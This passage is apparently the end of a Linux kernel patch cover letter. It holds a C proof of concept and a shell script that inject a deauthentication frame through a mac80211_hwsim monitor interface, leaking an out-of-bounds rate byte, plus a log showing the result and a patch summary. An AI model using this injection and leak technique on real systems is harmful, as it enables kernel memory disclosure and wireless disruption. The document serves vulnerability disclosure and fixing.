		die("socket(AF_PACKET)");
	if (setsockopt(fd, SOL_PACKET, PACKET_IGNORE_OUTGOING,
		       &one, sizeof(one)) < 0)
		die("setsockopt(PACKET_IGNORE_OUTGOING)");

	sll.sll_ifindex = ifindex;
	if (bind(fd, (struct sockaddr *)&sll, sizeof(sll)) < 0)
		die("bind(AF_PACKET)");

	return fd;
}

static int run_cmd(const char *cmd)
{
	int rc = system(cmd);

	if (rc == -1)
		die("system");
	if (WIFEXITED(rc))
		return WEXITSTATUS(rc);
	return 128;
}

static int get_newest_phy(char *phyname, size_t phyname_len)
{
	FILE *fp = popen(IW_BIN " phy 2>/dev/null", "r");
	char line[256];
	int best_id = -1;
	char best_name[IFNAMSIZ] = {0};

	if (!fp)
		die("popen(iw phy)");

	while (fgets(line, sizeof(line), fp)) {
		char candidate[IFNAMSIZ];
		int id;

		if (sscanf(line, "Wiphy phy%d", &id) == 1) {
			snprintf(candidate, sizeof(candidate), "phy%d", id);
			if (id > best_id) {
				best_id = id;
				snprintf(best_name, sizeof(best_name), "%s", candidate);
			}
		}
	}

	pclose(fp);
	if (best_id < 0)
		return 0;
	snprintf(phyname, phyname_len, "%s", best_name);
	return 1;
}

static void self_setup_radio(struct nl_ctx *ctx)
{
	char phyname[IFNAMSIZ] = {0};
	char cmd[256];
	int tries;
	uint32_t radio_id;

	radio_id = hwsim_new_radio(ctx);
	fprintf(stderr, "created_radio_id=%u\n", radio_id);

	for (tries = 0; tries < 50; tries++) {
		if (get_newest_phy(phyname, sizeof(phyname)))
			break;
		usleep(100000);
	}

	if (!phyname[0]) {
		fprintf(stderr, "failed to discover created wiphy\n");
		exit(1);
	}

	snprintf(cmd, sizeof(cmd),
		 IW_BIN " phy %s interface add mon0 type monitor flags none",
		 phyname);
	if (run_cmd(cmd) != 0) {
		fprintf(stderr, "failed to create monitor interface\n");
		exit(1);
	}
	if (run_cmd(IP_BIN " link set mon0 up") != 0) {
		fprintf(stderr, "failed to bring mon0 up\n");
		exit(1);
	}
	if (run_cmd(IW_BIN " dev mon0 set channel 1 HT20") != 0) {
		fprintf(stderr, "failed to set mon0 channel\n");
		exit(1);
	}
}

static void build_injected_frame(uint8_t *buf, size_t *len, const uint8_t *sa)
{
	struct ieee80211_radiotap_header_small *rtap = (void *)buf;
	struct deauth_frame *frm = (void *)(buf + sizeof(*rtap) + 1);

	memset(buf, 0, 64);
	rtap->it_version = 0;
	rtap->it_pad = 0;
	rtap->it_len = sizeof(*rtap) + 1;
	rtap->it_present = 1U << IEEE80211_RADIOTAP_RATE;
	buf[sizeof(*rtap)] = 2;

	frm->frame_control = htole16(0x00c0);
	frm->duration = 0;
	memset(frm->addr1, 0xff, sizeof(frm->addr1));
	memcpy(frm->addr2, sa, 6);
	memcpy(frm->addr3, sa, 6);
	frm->seq_ctrl = 0;
	frm->reason = htole16(1);

	*len = sizeof(*rtap) + 1 + sizeof(*frm);
}

static void send_injected_frame(const char *ifname)
{
	int fd;
	int ifindex;
	struct sockaddr_ll sll = {
		.sll_family = AF_PACKET,
		.sll_protocol = htons(ETH_P_ALL),
	};
	struct ifreq ifr;
	uint8_t frame[128];
	size_t len;

	fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
	if (fd < 0)
		die("socket(send AF_PACKET)");

	memset(&ifr, 0, sizeof(ifr));
	snprintf(ifr.ifr_name, sizeof(ifr.ifr_name), "%s", ifname);
	if (ioctl(fd, SIOCGIFINDEX, &ifr) < 0)
		die("ioctl(SIOCGIFINDEX)");
	ifindex = ifr.ifr_ifindex;

	if (ioctl(fd, SIOCGIFHWADDR, &ifr) < 0)
		die("ioctl(SIOCGIFHWADDR)");
	build_injected_frame(frame, &len, (uint8_t *)ifr.ifr_hwaddr.sa_data);

	sll.sll_ifindex = ifindex;
	if (sendto(fd, frame, len, 0, (struct sockaddr *)&sll, sizeof(sll)) < 0)
		die("sendto(mon0)");

	close(fd);
}

static int field_align(int idx)
{
	switch (idx) {
	case IEEE80211_RADIOTAP_TSFT:
		return 8;
	case IEEE80211_RADIOTAP_CHANNEL:
	case IEEE80211_RADIOTAP_FHSS:
	case IEEE80211_RADIOTAP_LOCK_QUALITY:
	case IEEE80211_RADIOTAP_TX_ATTENUATION:
	case IEEE80211_RADIOTAP_DB_TX_ATTENUATION:
	case IEEE80211_RADIOTAP_RX_FLAGS:
	case IEEE80211_RADIOTAP_TX_FLAGS:
		return 2;
	default:
		return 1;
	}
}

static int field_size(int idx)
{
	switch (idx) {
	case IEEE80211_RADIOTAP_TSFT:
		return 8;
	case IEEE80211_RADIOTAP_FLAGS:
	case IEEE80211_RADIOTAP_RATE:
	case IEEE80211_RADIOTAP_DBM_ANTSIGNAL:
	case IEEE80211_RADIOTAP_DBM_ANTNOISE:
	case IEEE80211_RADIOTAP_DBM_TX_POWER:
	case IEEE80211_RADIOTAP_ANTENNA:
	case IEEE80211_RADIOTAP_DB_ANTSIGNAL:
	case IEEE80211_RADIOTAP_DB_ANTNOISE:
	case IEEE80211_RADIOTAP_RTS_RETRIES:
	case IEEE80211_RADIOTAP_DATA_RETRIES:
		return 1;
	case IEEE80211_RADIOTAP_CHANNEL:
		return 4;
	case IEEE80211_RADIOTAP_FHSS:
	case IEEE80211_RADIOTAP_LOCK_QUALITY:
	case IEEE80211_RADIOTAP_TX_ATTENUATION:
	case IEEE80211_RADIOTAP_DB_TX_ATTENUATION:
	case IEEE80211_RADIOTAP_RX_FLAGS:
	case IEEE80211_RADIOTAP_TX_FLAGS:
		return 2;
	default:
		return 0;
	}
}

static int parse_tx_status(const uint8_t *buf, size_t len, struct tx_status_result *out)
{
	const struct ieee80211_radiotap_header_small *rtap = (const void *)buf;
	uint16_t hdr_len;
	uint32_t present;
	size_t pos;
	int idx;

	memset(out, 0, sizeof(*out));

	if (len < sizeof(*rtap))
		return 0;
	if (rtap->it_version != 0)
		return 0;
	hdr_len = get_le16(&rtap->it_len);
	present = get_le32(&rtap->it_present);
	if (hdr_len > len || hdr_len < sizeof(*rtap))
		return 0;
	if (!(present & (1U << IEEE80211_RADIOTAP_TX_FLAGS)))
		return 0;

	pos = sizeof(*rtap);
	for (idx = 0; idx <= IEEE80211_RADIOTAP_DATA_RETRIES; idx++) {
		int sz;
		int al;

		if (!(present & (1U << idx)))
			continue;
		sz = field_size(idx);
		al = field_align(idx);
		if (!sz)
			return 0;
		pos = (pos + (size_t)al - 1) & ~((size_t)al - 1);
		if (pos + (size_t)sz > hdr_len)
			return 0;
		switch (idx) {
		case IEEE80211_RADIOTAP_RATE:
			out->saw_rate = 1;
			out->rate = buf[pos];
			break;
		case IEEE80211_RADIOTAP_TX_FLAGS:
			out->txflags = get_le16(buf + pos);
			break;
		case IEEE80211_RADIOTAP_DATA_RETRIES:
			out->retries = buf[pos];
			break;
		default:
			break;
		}
		pos += (size_t)sz;
	}

	return 1;
}

static int recv_tx_status_packet(int fd, struct tx_status_result *out)
{
	uint8_t buf[4096];
	struct pollfd pfd = {
		.fd = fd,
		.events = POLLIN,
	};
	time_t start = time(NULL);

	for (;;) {
		ssize_t len;
		int ret;

		ret = poll(&pfd, 1, 5000);
		if (ret < 0)
			die("poll(packet)");
		if (ret == 0) {
			if (time(NULL) - start > 10)
				return 0;
			continue;
		}

		len = recv(fd, buf, sizeof(buf), 0);
		if (len < 0)
			die("recv(packet)");
		if (parse_tx_status(buf, (size_t)len, out))
			return 1;
	}
}

int main(int argc, char **argv)
{
	struct nl_ctx nl;
	struct rx_result rx;
	struct tx_status_result status;
	int pkt_fd;
	int self_setup = argc > 1 && strcmp(argv[1], "--self-setup") == 0;

	(void)argv;

	nl_open(&nl);
	if (self_setup)
		self_setup_radio(&nl);
	hwsim_register(&nl);

	pkt_fd = open_packet_socket("mon0");
	send_injected_frame("mon0");

	if (!recv_hwsim_frame(&nl, &rx)) {
		fprintf(stderr, "did not receive HWSIM_CMD_FRAME\n");
		return 1;
	}

	if (!(rx.flags & HWSIM_TX_CTL_REQ_TX_STATUS)) {
		fprintf(stderr, "kernel frame did not request TX status\n");
		return 1;
	}

	send_hwsim_status(&nl, &rx);

	if (!recv_tx_status_packet(pkt_fd, &status)) {
		fprintf(stderr, "did not receive monitor TX-status packet\n");
		return 1;
	}

	printf("tx_status_rate_present=%d\n", status.saw_rate);
	printf("tx_status_rate_byte=%u\n", status.rate);
	printf("tx_status_txflags=0x%04x\n", status.txflags);
	printf("tx_status_retries=%u\n", status.retries);

	if (!status.saw_rate || status.rate != 2) {
		printf("RESULT=triggered\n");
		return 0;
	}

	fprintf(stderr, "unexpected in-bounds-looking rate byte %u\n", status.rate);
	return 2;
}
------END poc.c--------

------BEGIN poc.sh------
#!/bin/sh
set -eu

dir=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)

sysctl -w kernel.panic_on_warn=0 >/dev/null

iw dev mon0 del >/dev/null 2>&1 || true
iw phy phy0 interface add mon0 type monitor flags none
ip link set mon0 up
iw dev mon0 set channel 1 HT20

make -C "$dir" clean all
"$dir/poc"
------END poc.sh--------

----BEGIN crash log----
No kernel crash or KASAN report is triggered for idx=12 because
mac80211_hwsim sets sband->bitrates = data->rates, which is embedded
inside struct mac80211_hwsim_data; indexing sband->bitrates[12] reads
adjacent fields within the same object and leaks an out-of-bounds rate
byte into the monitor radiotap header instead of the expected 1 Mbps
value (rate byte 2):

make: Entering directory '/root'
rm -f poc
cc -O2 -Wall -Wextra -o poc poc.c
make: Leaving directory '/root'
tx_status_rate_present=1
tx_status_rate_byte=77
tx_status_txflags=0x0000
tx_status_retries=0
RESULT=triggered
-----END crash log-----

Best regards,
Luxiao Xu


Luxiao Xu (1):
  wifi: mac80211: validate TX status rate index

 net/mac80211/cfg.c    |  5 ++++-
 net/mac80211/status.c | 43 +++++++++++++++++++++++++++++++++++--------
 2 files changed, 39 insertions(+), 9 deletions(-)

-- 
2.43.0

